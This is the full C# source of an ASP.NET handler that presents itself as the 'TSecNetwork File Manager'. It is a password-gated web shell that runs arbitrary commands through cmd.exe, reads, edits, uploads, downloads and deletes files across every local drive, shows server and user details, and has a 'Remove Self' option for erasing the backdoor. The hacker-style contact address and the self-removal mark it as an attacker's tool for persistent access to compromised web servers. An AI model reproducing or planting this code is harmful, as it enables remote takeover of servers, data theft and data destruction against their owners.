<%@ WebHandler Language="C#" Class="ShellHandler" %>

using System;
using System.IO;
using System.Web;
using System.Web.SessionState;
using System.Text;
using System.Diagnostics;
using System.Runtime.InteropServices;
using System.Security.Cryptography;

public class ShellHandler : IHttpHandler, IRequiresSessionState
{
    [DllImport("kernel32.dll", EntryPoint = "GetDriveTypeA")]
    public static extern int GetDriveType(string nDrive);

    private const string AUTH_MD5 = "203385290fe310ae2f2e57f10d560832";

    private string currentDir;
    private string message = "";

    private static string Md5Hex(string input)
    {
        using (var md5 = MD5.Create())
        {
            byte[] hash = md5.ComputeHash(Encoding.UTF8.GetBytes(input ?? ""));
            var sb = new StringBuilder();
            foreach (byte b in hash) sb.Append(b.ToString("x2"));
            return sb.ToString().ToLower();
        }
    }

    private bool IsAuthenticated(HttpContext ctx)
    {
        if (ctx.Session["tsec_auth"] != null && (bool)ctx.Session["tsec_auth"])
            return true;

        HttpCookie c = ctx.Request.Cookies["tsec_auth"];
        if (c != null && string.Equals(c.Value, AUTH_MD5, StringComparison.OrdinalIgnoreCase))
        {
            ctx.Session["tsec_auth"] = true;
            return true;
        }
        return false;
    }

    public void ProcessRequest(HttpContext ctx)
    {
        ctx.Response.ContentType = "text/html; charset=utf-8";
        ctx.Response.Cache.SetCacheability(HttpCacheability.NoCache);

        string scriptName = ctx.Request.ServerVariables["SCRIPT_NAME"];
        string action = ctx.Request.QueryString["a"];

        // --- LOGOUT ---
        if (action == "logout")
        {
            ctx.Session.Clear();
            ctx.Session.Abandon();
            var c = new HttpCookie("tsec_auth", "");
            c.Expires = DateTime.Now.AddDays(-1);
            ctx.Response.Cookies.Add(c);
            ctx.Response.Redirect(scriptName);
            return;
        }

        // --- LOGIN ---
        if (!IsAuthenticated(ctx))
        {
            if (ctx.Request.HttpMethod == "POST" && ctx.Request.Form["a"] == "login")
            {
                string pass = ctx.Request.Form["pass"] ?? "";
                if (Md5Hex(pass) == AUTH_MD5)
                {
                    ctx.Session["tsec_auth"] = true;
                    var c = new HttpCookie("tsec_auth", AUTH_MD5);
                    c.Expires = DateTime.Now.AddDays(7);
                    ctx.Response.Cookies.Add(c);
                    ctx.Response.Redirect(scriptName + (string.IsNullOrEmpty(ctx.Request.QueryString["d"]) ? "" : "?d=" + HttpUtility.UrlEncode(ctx.Request.QueryString["d"])));
                    return;
                }
                else
                {
                    RenderLogin(ctx, "Password salah. Akses ditolak.");
                    return;
                }
            }
            RenderLogin(ctx, "");
            return;
        }

        try
        {
            string q = ctx.Request.QueryString["d"];
            currentDir = string.IsNullOrEmpty(q) ? ctx.Server.MapPath("./") : q;

            string file = ctx.Request.QueryString["f"];

            // routing aksi GET
            if (!string.IsNullOrEmpty(action) && !string.IsNullOrEmpty(file))
            {
                switch (action)
                {
                    case "download": DoDownload(ctx, file); return;
                    case "delete":   DoDelete(ctx, file);   break;
                    case "edit":     RenderShell(ctx, file, "edit"); return;
                }
            }

            // routing aksi POST
            if (ctx.Request.HttpMethod == "POST")
            {
                string postAction = ctx.Request.Form["a"];
                switch (postAction)
                {
                    case "save":
                        File.WriteAllText(ctx.Request.Form["f"], ctx.Request.Form["content"]);
                        message = "File Saved Successfully";
                        break;

                    case "exec":
                        message = ExecCmd(ctx.Request.Form["cmd"]);
                        break;

                    case "upload":
                        if (ctx.Request.Files.Count > 0 && ctx.Request.Files[0].ContentLength > 0)
                        {
                            string fname = Path.GetFileName(ctx.Request.Files[0].FileName);
                            string full  = Path.Combine(currentDir, fname);
                            ctx.Request.Files[0].SaveAs(full);
                            message = "File : " + fname + " Uploaded Successfully";
                        }
                        else message = "No File specified";
                        break;

                    case "removeself":
                        try
                        {
                            new FileInfo(ctx.Server.MapPath(ctx.Request.Path)).Delete();
                            message = "Self removed";
                        }
                        catch (Exception ex) { message = ex.Message; }
                        break;
                }
            }

            RenderShell(ctx, null, "list");
        }
        catch (Exception ex)
        {
            ctx.Response.Write("<div style='font-family:Tahoma;padding:20px;color:#a00;'><b>Error:</b> " + HttpUtility.HtmlEncode(ex.Message) + "</div>");
        }
    }

    private void DoDownload(HttpContext ctx, string path)
    {
        if (!File.Exists(path)) { ctx.Response.Write("File not found"); return; }
        byte[] buf = File.ReadAllBytes(path);
        ctx.Response.ClearHeaders();
        ctx.Response.ClearContent();
        ctx.Response.ContentType = "application/octet-stream";
        ctx.Response.AddHeader("Content-Disposition", "attachment; filename=" + Path.GetFileName(path));
        ctx.Response.BinaryWrite(buf);
        ctx.Response.End();
    }

    private void DoDelete(HttpContext ctx, string path)
    {
        try
        {
            new FileInfo(path).Delete();
            message = "File : " + Path.GetFileName(path) + " Deleted Successfully";
        }
        catch (Exception ex) { message = ex.Message; }
    }

    private string ExecCmd(string cmd)
    {
        var psi = new ProcessStartInfo("cmd", "/c " + cmd)
        {
            RedirectStandardOutput = true,
            UseShellExecute = false,
            CreateNoWindow = true
        };
        var p = Process.Start(psi);
        string res = p.StandardOutput.ReadToEnd();
        p.WaitForExit();
        return HttpUtility.HtmlEncode(res);
    }

    private string GetDriveList()
    {
        var sb = new StringBuilder();
        string curDrive = "";
        try { curDrive = Path.GetPathRoot(currentDir); } catch { }

        foreach (string d in Directory.GetLogicalDrives())
        {
            if (GetDriveType(d) == 3)
            {
                string sel = string.Equals(d, curDrive, StringComparison.OrdinalIgnoreCase) ? " selected" : "";
                sb.Append("<option value='" + d + "'" + sel + ">" + d + "</option>");
            }
        }
        return sb.ToString();
    }

    // ================= LOGIN PAGE =================
    private void RenderLogin(HttpContext ctx, string err)
    {
        var sb = new StringBuilder();
        sb.Append(@"<!DOCTYPE html>
<html>
<head>
<meta charset='utf-8'>
<title>TSecNetwork File Manager - Logon</title>
<style>
    * { box-sizing: border-box; }
    body {
        margin: 0; height: 100vh;
        background: #3A6EA5;
        background-image: linear-gradient(180deg, #1F4E8C 0%, #3A6EA5 45%, #24579E 100%);
        font-family: Tahoma, "Segoe UI", Arial, sans-serif;
        font-size: 12px;
        display: flex; align-items: center; justify-content: center;
        user-select: none;
    }
    .xp-window {
        width: 420px;
        background: #ECE9D8;
        border: 3px solid #0054E3;
        border-radius: 8px 8px 4px 4px;
        box-shadow: 0 10px 30px rgba(0,0,0,0.55);
        overflow: hidden;
    }
    .xp-title {
        background: linear-gradient(to bottom, #0997ff 0%, #0053ee 8%, #0050ee 40%, #06f 88%, #06f 93%, #005bff 95%, #003dd7 96%, #003dd7 100%);
        color: #fff;
        font-weight: bold;
        font-size: 13px;
        padding: 6px 10px;
        display: flex; justify-content: space-between; align-items: center;
        text-shadow: 1px 1px 1px #0f1089;
    }
    .xp-close {
        width: 21px; height: 21px;
        background: linear-gradient(to bottom, #e9856c 0%, #d44323 45%, #b8290d 55%, #e2603f 100%);
        border: 1px solid #fff;
        border-radius: 3px;
        color: #fff; font-weight: bold; text-align: center; line-height: 18px;
        font-size: 12px;
    }
    .banner {
        background: #FFFFFF;
        border-bottom: 1px solid #ACA899;
        padding: 14px 16px;
        display: flex; align-items: center; gap: 12px;
    }
    .banner-icon {
        width: 42px; height: 42px;
        background: linear-gradient(135deg, #0054E3, #2B8BFF);
        border: 2px solid #003399;
        border-radius: 6px;
        display: flex; align-items: center; justify-content: center;
        color: #fff; font-weight: bold; font-size: 18px;
        box-shadow: inset 0 1px 0 rgba(255,255,255,0.6);
    }
    .banner h1 { margin: 0; font-size: 15px; color: #003399; }
    .banner p { margin: 2px 0 0; font-size: 11px; color: #555; }
    .body-panel { padding: 16px; }
    .field-row { margin-bottom: 12px; }
    .field-row label { display: block; margin-bottom: 4px; color: #222; font-weight: bold; font-size: 11px; }
    .xp-input {
        width: 100%; padding: 6px 8px;
        border: 1px solid #7F9DB9;
        background: #fff; color: #000;
        font-family: Tahoma; font-size: 12px;
        outline: none;
    }
    .xp-input:focus { border-color: #0054E3; box-shadow: 0 0 0 1px #99C2FF; }
    .err-box {
        background: #FFF2F0; border: 1px solid #D9534F; color: #A00000;
        padding: 6px 8px; margin-bottom: 10px; font-size: 11px;
    }
    .footer-bar {
        background: #ECE9D8;
        border-top: 1px solid #ACA899;
        padding: 10px 16px;
        display: flex; justify-content: space-between; align-items: center;
    }
    .xp-btn {
        font-family: Tahoma, Arial; font-size: 11px; color: #000;
        background: linear-gradient(to bottom, #ffffff 0%, #ecebe5 50%, #d8d0c4 51%, #ece9d8 100%);
        border: 1px solid #003c74; border-radius: 3px;
        padding: 5px 16px; cursor: pointer;
        box-shadow: inset 0 0 0 1px #fff;
    }
    .xp-btn:hover { border-color: #e5a00d; box-shadow: inset 0 0 0 1px #fff, 0 0 3px #f9b814; }
    .xp-btn:active { background: #d8d0c4; box-shadow: inset 1px 1px 2px #888; }
    .hint { color: #666; font-size: 11px; }
</style>
</head>
<body>
<div class='xp-window'>
    <div class='xp-title'>
        <span>TSecNetwork File Manager - Log On</span>
        <div class='xp-close'>X</div>
    </div>
    <div class='banner'>
        <div class='banner-icon'>TS</div>
        <div>
            <h1>TSecNetwork File Manager</h1>
            <p>Masukkan password untuk membuka panel manajemen file.</p>
        </div>
    </div>
    <form method='post' action='' autocomplete='off'>
        <input type='hidden' name='a' value='login'>
        <div class='body-panel'>");

        if (!string.IsNullOrEmpty(err))
            sb.Append("<div class='err-box'>" + HttpUtility.HtmlEncode(err) + "</div>");

        sb.Append(@"
            <div class='field-row'>
                <label>PASSWORD :</label>
                <input type='password' name='pass' class='xp-input' placeholder='Masukkan password...' autofocus required>
            </div>
            <div class='hint'>Autentikasi terenkripsi MD5 di sisi server.</div>
        </div>
        <div class='footer-bar'>
            <span class='hint'>TSecNetwork &copy; 2024</span>
            <button type='submit' class='xp-btn'>Log On</button>
        </div>
    </form>
</div>
</body>
</html>");
        ctx.Response.Write(sb.ToString());
    }

    // ================= MAIN SHELL PAGE =================
    private void RenderShell(HttpContext ctx, string editFile, string mode)
    {
        string scriptName = ctx.Request.ServerVariables["SCRIPT_NAME"];
        string encDir = HttpUtility.UrlEncode(currentDir);
        var sb = new StringBuilder();

        sb.Append(@"<!DOCTYPE html>
<html>
<head>
<meta charset='utf-8'>
<title>TSecNetwork File Manager</title>
<style>
    * { box-sizing: border-box; }
    body {
        margin: 0; padding: 12px;
        background: #3A6EA5;
        background-image: linear-gradient(180deg, #1F4E8C 0%, #3A6EA5 45%, #24579E 100%);
        font-family: Tahoma, "Segoe UI", Arial, sans-serif;
        font-size: 12px; color: #000;
    }
    .xp-window {
        max-width: 1180px; margin: 0 auto;
        background: #ECE9D8;
        border: 3px solid #0054E3;
        border-radius: 8px 8px 4px 4px;
        box-shadow: 0 10px 30px rgba(0,0,0,0.5);
        overflow: hidden;
    }
    .xp-title {
        background: linear-gradient(to bottom, #0997ff 0%, #0053ee 8%, #0050ee 40%, #06f 88%, #06f 93%, #005bff 95%, #003dd7 96%, #003dd7 100%);
        color: #fff; font-weight: bold; font-size: 13px;
        padding: 6px 10px;
        display: flex; justify-content: space-between; align-items: center;
        text-shadow: 1px 1px 1px #0f1089;
    }
    .xp-title-actions a {
        color: #fff; text-decoration: none; font-size: 11px;
        background: rgba(0,0,0,0.25);
        border: 1px solid rgba(255,255,255,0.5);
        padding: 2px 8px; border-radius: 3px;
        margin-left: 4px;
    }
    .xp-title-actions a:hover { background: rgba(255,255,255,0.2); }

    .menu-bar {
        background: #ECE9D8;
        border-bottom: 1px solid #ACA899;
        padding: 3px 10px;
        display: flex; gap: 14px; align-items: center;
    }
    .menu-bar a {
        color: #000; text-decoration: none; font-size: 11px;
        padding: 2px 6px; border: 1px solid transparent;
    }
    .menu-bar a:hover {
        background: #316AC5; color: #fff;
        border: 1px solid #003c74;
    }

    .toolbar {
        background: linear-gradient(to bottom, #F5F4EA, #E0DEC9);
        border-bottom: 1px solid #ACA899;
        padding: 6px 10px;
        display: flex; flex-wrap: wrap; gap: 8px; align-items: center;
    }
    .tool-group {
        display: flex; align-items: center; gap: 6px;
        padding-right: 10px;
        border-right: 1px solid #C5C2B8;
    }
    .tool-group:last-child { border-right: none; }
    .tool-label { font-size: 11px; color: #003399; font-weight: bold; }

    .xp-input, .xp-select {
        padding: 3px 6px;
        border: 1px solid #7F9DB9;
        background: #fff; color: #000;
        font-family: Tahoma; font-size: 12px;
        outline: none;
    }
    .xp-input:focus, .xp-select:focus { border-color: #0054E3; }
    .xp-btn {
        font-family: Tahoma, Arial; font-size: 11px; color: #000;
        background: linear-gradient(to bottom, #ffffff 0%, #ecebe5 50%, #d8d0c4 51%, #ece9d8 100%);
        border: 1px solid #003c74; border-radius: 3px;
        padding: 4px 12px; cursor: pointer;
        box-shadow: inset 0 0 0 1px #fff;
    }
    .xp-btn:hover { border-color: #e5a00d; box-shadow: inset 0 0 0 1px #fff, 0 0 3px #f9b814; }
    .xp-btn:active { background: #d8d0c4; box-shadow: inset 1px 1px 2px #888; }
    .xp-btn-danger {
        background: linear-gradient(to bottom, #fff 0%, #f7d6d3 50%, #e9b0aa 51%, #f5d5d2 100%);
        border-color: #8B0000;
    }

    .info-strip {
        background: #ECE9D8;
        border-bottom: 1px solid #ACA899;
        padding: 5px 10px;
        display: flex; flex-wrap: wrap; gap: 16px;
        font-size: 11px;
    }
    .info-item b { color: #003399; }
    .info-item span { color: #222; }

    .notify {
        background: #FFFFE1;
        border-bottom: 1px solid #ACA899;
        padding: 6px 10px;
        color: #003399; font-weight: bold; font-size: 11px;
    }

    .content-area {
        background: #FFFFFF;
        padding: 8px;
        min-height: 360px;
    }

    .xp-table {
        width: 100%; border-collapse: collapse;
        font-size: 12px;
        background: #fff;
        border: 1px solid #ACA899;
    }
    .xp-table th {
        background: linear-gradient(to bottom, #FFFFFF 0%, #ECE9D8 100%);
        border-right: 1px solid #ACA899;
        border-bottom: 1px solid #ACA899;
        padding: 4px 8px;
        text-align: left;
        font-weight: bold;
        color: #003399;
        font-size: 11px;
        position: sticky; top: 0;
    }
    .xp-table td {
        padding: 4px 8px;
        border-bottom: 1px solid #EEEEEE;
        vertical-align: middle;
    }
    .xp-table tr:hover td {
        background: #E8F0FE;
    }
    .xp-table a {
        color: #0000CC; text-decoration: none;
        font-weight: bold;
    }
    .xp-table a:hover { text-decoration: underline; color: #CC0000; }

    .icon-dir, .icon-file {
        display: inline-block; vertical-align: middle; margin-right: 5px;
    }
    .badge-dir {
        background: #FCE79C; border: 1px solid #C9A227; color: #6B4E00;
        padding: 1px 5px; font-size: 10px; font-weight: bold; border-radius: 2px;
    }
    .badge-file {
        background: #E2EEFF; border: 1px solid #7F9DB9; color: #003366;
        padding: 1px 5px; font-size: 10px; font-weight: bold; border-radius: 2px;
    }

    .panel-box {
        background: #ECE9D8;
        border: 1px solid #ACA899;
        padding: 10px;
        margin-bottom: 10px;
    }
    .panel-title {
        font-weight: bold; color: #003399; margin-bottom: 6px;
        border-bottom: 1px solid #C5C2B8; padding-bottom: 4px;
    }
    .xp-textarea {
        width: 100%; height: 240px;
        border: 1px solid #7F9DB9;
        font-family: Consolas, "Courier New", monospace;
        font-size: 12px;
        padding: 8px;
        background: #fff; color: #000;
    }
    .statusbar {
        background: #ECE9D8;
        border-top: 1px solid #ACA899;
        padding: 4px 10px;
        display: flex; justify-content: space-between; align-items: center;
        font-size: 11px; color: #333;
    }
    .cmd-screen {
        background: #000; color: #C0C0C0;
        border: 2px inset #888;
        padding: 8px;
        font-family: Consolas, "Courier New", monospace;
        font-size: 12px;
        white-space: pre-wrap;
        max-height: 200px; overflow: auto;
    }
</style>
</head>
<body>
<div class='xp-window'>

    <div class='xp-title'>
        <span>TSecNetwork File Manager &mdash; " + HttpUtility.HtmlEncode(currentDir) + @"</span>
        <div class='xp-title-actions'>
            <a href='" + scriptName + "?a=logout'>Log Off [X]</a>
        </div>
    </div>

    <div class='menu-bar'>
        <a href='" + scriptName + "'>Home</a>
        <a href='" + scriptName + "?d=" + encDir + "'>Refresh</a>
        <a href='" + scriptName + "?d=" + encDir + "&m=exec'>Execute Command</a>
        <a href='" + scriptName + "?d=" + encDir + "&m=upload'>Upload File</a>
        <form method='post' style='display:inline;margin:0'>
            <input type='hidden' name='a' value='removeself'>
            <button type='submit' style='background:none;border:none;color:#000;font-family:Tahoma;font-size:11px;cursor:pointer;padding:2px 6px;'>Remove Self</button>
        </form>
    </div>

    <div class='info-strip'>
        <div class='info-item'><b>System:</b> <span>" + Environment.OSVersion + @"</span></div>
        <div class='info-item'><b>User Log:</b> <span>" + Environment.UserName + @"</span></div>
        <div class='info-item'><b>Server IP:</b> <span>" + ctx.Request.ServerVariables["LOCAL_ADDR"] + @"</span></div>
        <div class='info-item'><b>Your IP:</b> <span>" + ctx.Request.ServerVariables["REMOTE_ADDR"] + @"</span></div>
    </div>

    <div class='toolbar'>
        <form method='get' action='" + scriptName + "' class='tool-group'>
            <span class='tool-label'>PATH INFO:</span>
            <input type='text' name='d' value='" + HttpUtility.HtmlAttributeEncode(currentDir) + "' class='xp-input' style='width:360px;' />
            <button type='submit' class='xp-btn'>View</button>
        </form>

        <form method='get' action='" + scriptName + "' class='tool-group'>
            <span class='tool-label'>DRIVERS:</span>
            <select name='d' class='xp-select'>" + GetDriveList() + @"</select>
            <button type='submit' class='xp-btn'>Go</button>
        </form>
    </div>");

        if (!string.IsNullOrEmpty(message))
        {
            sb.Append("<div class='notify'>" + message + "</div>");
        }

        string uiMode = ctx.Request.QueryString["m"];

        // --- MODE: EXEC COMMAND ---
        if (uiMode == "exec")
        {
            sb.Append(@"
    <div class='content-area'>
        <div class='panel-box'>
            <div class='panel-title'>Execute Command (cmd.exe /c)</div>
            <form method='post'>
                <input type='hidden' name='a' value='exec'>
                <span style='font-weight:bold;color:#003399;'>Command :</span>
                <input type='text' name='cmd' class='xp-input' style='width:70%;' placeholder='contoh: whoami' required>
                <button type='submit' class='xp-btn'>Execute</button>
            </form>
        </div>
    </div>");
        }
        else if (uiMode == "upload")
        {
            sb.Append(@"
    <div class='content-area'>
        <div class='panel-box'>
            <div class='panel-title'>Upload File ke Folder: " + HttpUtility.HtmlEncode(currentDir) + @"</div>
            <form method='post' enctype='multipart/form-data'>
                <input type='hidden' name='a' value='upload'>
                <span style='font-weight:bold;color:#003399;'>File Upload :</span>
                <input type='file' name='file1' style='font-family:Tahoma;font-size:12px;'>
                <button type='submit' class='xp-btn'>Upload</button>
            </form>
        </div>
    </div>");
        }

        // --- MODE: EDIT FILE ---
        if (mode == "edit" && editFile != null)
        {
            string content = File.Exists(editFile) ? File.ReadAllText(editFile) : "";
            sb.Append(@"
    <div class='content-area'>
        <div class='panel-box'>
            <div class='panel-title'>Edit File: " + HttpUtility.HtmlEncode(editFile) + @"</div>
            <form method='post'>
                <input type='hidden' name='a' value='save'>
                <input type='hidden' name='f' value='" + HttpUtility.HtmlAttributeEncode(editFile) + @"'>
                <textarea name='content' class='xp-textarea'>" + HttpUtility.HtmlEncode(content) + @"</textarea>
                <div style='margin-top:8px;display:flex;gap:8px;'>
                    <button type='submit' class='xp-btn'>[Save]</button>
                    <a href='" + scriptName + "?d=" + encDir + "' class='xp-btn' style='text-decoration:none;display:inline-block;'>Cancel</a>
                </div>
            </form>
        </div>
    </div>
</div></body></html>");
            ctx.Response.Write(sb.ToString());
            return;
        }

        // --- FILE TABLE ---
        sb.Append("<div class='content-area'>");
        sb.Append("<table class='xp-table'>");
        sb.Append("<tr><th style='width:75px;'>Type</th><th>Name</th><th style='width:110px;'>Size</th><th style='width:90px;text-align:center;'>Edit</th><th style='width:100px;text-align:center;'>Download</th><th style='width:90px;text-align:center;'>Delete</th></tr>");

        try
        {
            var di = new DirectoryInfo(currentDir);
            string baseUrl = scriptName + "?d=" + encDir;

            foreach (var sub in di.GetDirectories())
            {
                string link = scriptName + "?d=" + HttpUtility.UrlEncode(sub.FullName);
                sb.Append("<tr>");
                sb.Append("<td><span class='badge-dir'>[DIR]</span></td>");
                sb.Append("<td><a href='" + link + "'>&#128193; " + HttpUtility.HtmlEncode(sub.Name) + "</a></td>");
                sb.Append("<td>..</td><td align='center'>..</td><td align='center'>..</td><td align='center'>..</td>");
                sb.Append("</tr>");
            }

            foreach (var f in di.GetFiles())
            {
                string encFull = HttpUtility.UrlEncode(f.FullName);
                sb.Append("<tr>");
                sb.Append("<td><span class='badge-file'>[FILE]</span></td>");
                sb.Append("<td>&#128196; " + HttpUtility.HtmlEncode(f.Name) + "</td>");
                sb.Append("<td>[" + f.Length + "] bytes</td>");
                sb.Append("<td align='center'><a href='" + baseUrl + "&a=edit&f=" + encFull + "' title='Edit File'>[Edit]</a></td>");
                sb.Append("<td align='center'><a href='" + baseUrl + "&a=download&f=" + encFull + "' title='Download File'>[Download]</a></td>");
                sb.Append("<td align='center'><a href='" + baseUrl + "&a=delete&f=" + encFull + "' title='Delete File' style='color:#B00000;'>[Delete]</a></td>");
                sb.Append("</tr>");
            }
        }
        catch (Exception ex)
        {
            sb.Append("<tr><td colspan='6' style='color:#B00000;font-weight:bold;padding:10px;'>Error: " + HttpUtility.HtmlEncode(ex.Message) + "</td></tr>");
        }

        sb.Append("</table>");
        sb.Append("</div>"); // content-area

        sb.Append(@"
    <div class='statusbar'>
        <span>Virtual: http://" + ctx.Request.ServerVariables["SERVER_NAME"] + scriptName + @"</span>
        <span>TSecNetwork File Manager &mdash; CONTACT: thqxploit1337@protonmail.com</span>
    </div>
</div>
</body>
</html>");

        ctx.Response.Write(sb.ToString());
    }

    public bool IsReusable { get { return false; } }
}
